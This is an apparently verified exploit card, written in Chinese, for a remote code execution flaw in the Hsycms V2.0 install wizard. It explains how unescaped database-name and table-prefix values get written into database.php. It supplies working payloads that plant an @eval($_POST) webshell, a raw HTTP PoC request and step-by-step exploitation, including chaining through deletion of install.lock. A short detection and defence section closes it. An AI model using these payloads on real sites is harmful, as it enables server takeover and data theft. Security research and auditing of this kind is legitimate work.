---
id: web-php-rce-hsycms-install-write-config-dbname-prefix-injection
title: Hsycms 安装向导写配置 getshell：write_config 用 str_replace 写 database.php，数据库名闭合引号直写 @eval；表前缀注入须先让 register_administrator 的 update 语句合法执行
type: scenario
domain: web
path: web/php/rce
technique: hsycms-install-write-config-dbname-prefix-injection
tags:
- php
- thinkphp
- cms
- rce
- config-injection
- install
- code-audit
- sqli-adjacent
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1293
  verified_at: '2026-12-15T06:40:20+08:00'
  notes: 已对照原文及图16-24核对：config()/sql()/write_config str_replace 写 database.php；数据库名 hsy',@eval($_POST['p']),# 与表前缀 sy_user` set password=1 or '.@eval($_POST["q"]).'# 两条 payload 及 10501 PDOException、database.php 输出均一致；dedup new；path web/php/rce、domain=web；无赛事名。
url: /docs/web/php/rce/web-php-rce-hsycms-install-write-config-dbname-prefix-injection/
draft: false
kb_aliases:
- Hsycms 写配置 getshell
- Hsycms 安装 getshell
- write_config 配置注入
- 数据库名注入 @eval
- 表前缀注入 update 绕过
- database.php 写入 getshell
- str_replace db.tpl
---

## 一句话结论

Hsycms V2.0 安装向导 `app/install/controller/Index.php` 的 `config()` 把 POST 的数据库参数存入 `session('db_config')`，`sql()` 随后 `create_tables` → `register_administrator($db, $prefix, $admin)` → `write_config($dbconfig)`；`write_config`（app/install/common.php）只是读 `install/data/db.tpl` 模板做 `str_replace("[{{$name}}]", $value, ...)` 后 `file_put_contents(APP_PATH.'database.php', $conf)`，配置值不转义 → 数据库名填 `hsy',@eval($_POST['p']),#` 就闭合引号把 `@eval` 写进 `database.php`（`'database' => 'hsy',@eval($_POST['p']),#'`），访问站点即执行；表前缀也能注入，但要先过 `register_administrator` 中 `update \`[PREFIX]user\` set password='[PASS]' where username='admin'` 的 SQL 拼接——直接塞引号会 PDOException 10501 中断，需构造 `sy_user` set password=1 or '.@eval($_POST["q"]).'#` 让该语句语法合法执行成功后，才轮到写配置。

## 原理

- **配置写入不转义**（app/install/common.php）：
  ```php
  function write_config($config){
      if(is_array($config)){
          $conf = file_get_contents(APP_PATH.'install/data/db.tpl');
          foreach ($config as $name => $value) { $conf = str_replace("[{{$name}}]", $value, $conf); }
          file_put_contents(APP_PATH.'install/data/install.lock', 'ok');
          if(file_put_contents(APP_PATH.'database.php', $conf)){ ... }
      }
  }
  ```
  `db.tpl` 里是 `'database' => '[{{database}}]'` 这类单引号字符串占位；`str_replace` 原样替换用户输入的 `$value`，无 `addslashes`/`var_export`。
- **安装流**：`config()` 把表单 `$db` 组成 `[$type,$hostname,$database,$username,$password,$hostport,$prefix]` 存 `session('db_config')`，并 `CREATE DATABASE IF NOT EXISTS \`{$dbname}\`` 后跳 `install/index/sql`；`sql()` 里 `$dbconfig = session('db_config')` → `create_tables($db, $prefix)` → `register_administrator($db,$prefix,$admin)` → `write_config($dbconfig)`。
- **数据库名直接注入（原文"顺利 Getshell"）**：数据库名填 `hsy',@eval($_POST['p']),#`，写出的 `database.php` 中：
  ```php
  'database' => 'hsy',@eval($_POST['p']),#',
  ```
  单引号被闭合、逗号结束该数组元素，`@eval($_POST['p'])` 成为顶层语句，`#'` 注释掉余下（注意 `#` 在单行上注释到行尾，后面 `',` 被忽略）；只要 `database.php` 被 include（访问任何走入口/下次请求），`$_POST['p']` 即被 eval。`CREATE DATABASE IF NOT EXISTS \`hsy',@eval($_POST['p']),#\`` 的反引号标识符在 MySQL 里合法，因此前面的建库也没报错。
- **表前缀为什么更绕**：`register_administrator` 在 `write_config` **之前**执行，且把 `prefix` 拼进 `update \`[PREFIX]user\` set password='[PASS]' where username='admin';` 交给 `$db->execute($sql)`。prefix 直接写 `sy_',@eval($_POST['p']),#` 会得到
  ```
  update `sy_',@eval($_POST['p']),#user` set password='21232f297a57a5a743894a0e4a801fc3' where username='admin'
  ```
  SQL 语法/执行报错（原文报错页 10501 PDOException，Connection.php line 463，call stack: register_administrator → common.php），流程中断，根本走不到 write_config。
- **让 update 先合法执行的首缀 payload**：`sy_user` set password=1 or '.@eval($_POST["q"]).'#` —— 拼出来的 SQL 变成：
  ```sql
  update `sy_user` set password=1 or '.@eval($_POST["q"]).'#user` set password='21232f297a57a5a743894a0e4a801fc3' where username='admin'
  ```
  `#` 把后半截注释掉，`password=1 or '...'`（字符串转 0，1 or 0 = 1）合法执行 → 走到 `write_config`；写入 `database.php` 的 `prefix` 行变为：
  ```php
  'prefix' => 'sy_user` set password=1 or '.@eval($_POST["q"]).'#',
  ```
  该行是"字符串 `.` `@eval(...)` `.` 字符串"的拼接表达式，include 时执行 `@eval($_POST["q"])`。
- **关键思路**：配置注入 payload 的目标是"闭合配置文件里的引号"，但途中若还经过同值拼 SQL 的逻辑（register_administrator / CREATE DATABASE），payload 必须使这些 SQL 也语法合法（用 `#` 注释余下、用 `or` 让逻辑成立），否则先报错，配置写盘永远到不了。

## 触发条件

- Hsycms V2.0 安装向导可访问（`install/index`）；已安装状态下由后台任意文件删除删 `app/install/data/install.lock` 重新打开（原文链路），或安装残留未锁。
- 能提交安装表单到 config 步骤并在 session 流中走到 sql 步骤（config 成功后 `redirect('install/index/sql')`）。
- 写入目标 `database.php` 可写（Web 目录权限）。
- 数据库可达（config 里 `\think\Db::connect` 与建库/建表要能成功）。

## 利用步骤

1. （前置）通过后台任意文件删除 `app/install/data/install.lock`（或环境本来未锁），访问 `/index.php/install/index` 进入安装向导。
2. 数据库配置页：数据库名填 `hsy',@eval($_POST['p']),#`，其余（username/password 等）按实际可连库填写，提交 → 后台执行建库并跳 `install/index/sql`。
3. `sql()` 依次建表、注册管理员、`write_config` 写 `database.php`（含注入行）。
4. 访问站点任意经 `database.php` 的页面（如首页/`/index.php`），带 `p=<?php phpinfo();?>` POST：`@eval($_POST['p'])` 执行 → getshell。
5. （表前缀路线）若只能用表前缀注入：`prefix` 填 `sy_user` set password=1 or '.@eval($_POST["q"]).'#`，让 `register_administrator` 的 update 合法通过，随后写配置 `prefix` 行接 `.@eval($_POST["q"]).'` 触发；请求带 `q=...` 执行。

## PoC

```
# 数据库名注入（原文成功路径）
POST /index.php/install/index/config HTTP/1.1
Content-Type: application/x-www-form-urlencoded

type=mysql&hostname=127.0.0.1&database=hsy',@eval($_POST['p']),#&username=root&password=...&hostport=3306&prefix=sy_

# 写出的 database.php（片段）
'database' => 'hsy',@eval($_POST['p']),#',

# 表前缀注入（需让 register_administrator 的 update 先合法）
prefix=sy_user` set password=1 or '.@eval($_POST["q"]).'#
-- 生成 SQL：
update `sy_user` set password=1 or '.@eval($_POST["q"]).'#user` set password='21232f297a57a5a743894a0e4a801fc3' where username='admin'
-- 写出的 database.php（片段）：
'prefix' => 'sy_user` set password=1 or '.@eval($_POST["q"]).'#',
```

## 变体与关联

- 同族 install 写配置注入：web-php-rce-install-config-unescaped-dbname、web-php-rce-dcr-cms-install-tablepre-config-injection、web-php-rce-jms-install-prefix-config-injection、web-php-rce-discuz-install-lock-reinstall-tablepre-config-injection、web-php-rce-douphp-config-reinstall-file-put-contents。
- 删除 install.lock 的前置：本系列任意文件删除卡；CMS 重装 install-lock 判锁缺陷卡。
- 表前缀/数据库名在 install 路径被 SQL 拼接（register_administrator）时 payload 需"双语法合法"的通用技巧亦可见其他 install 案例。

## 检测与防御

- 安装向导用 `var_export()`/模板转义/白名单写配置（数据库名、前缀做 `[a-zA-Z0-9_]` 校验）。
- 安装完成后删除 install 目录、保留 install.lock 并禁止重装。
- 审计：搜 install 目录的 `file_put_contents(`+`str_replace`；搜 `write_config`；搜 `str_replace` 拼 SQL 的 `update ... [PREFIX]user`。
- WAF：拦截 install 参数中的引号/`#`/`eval`。
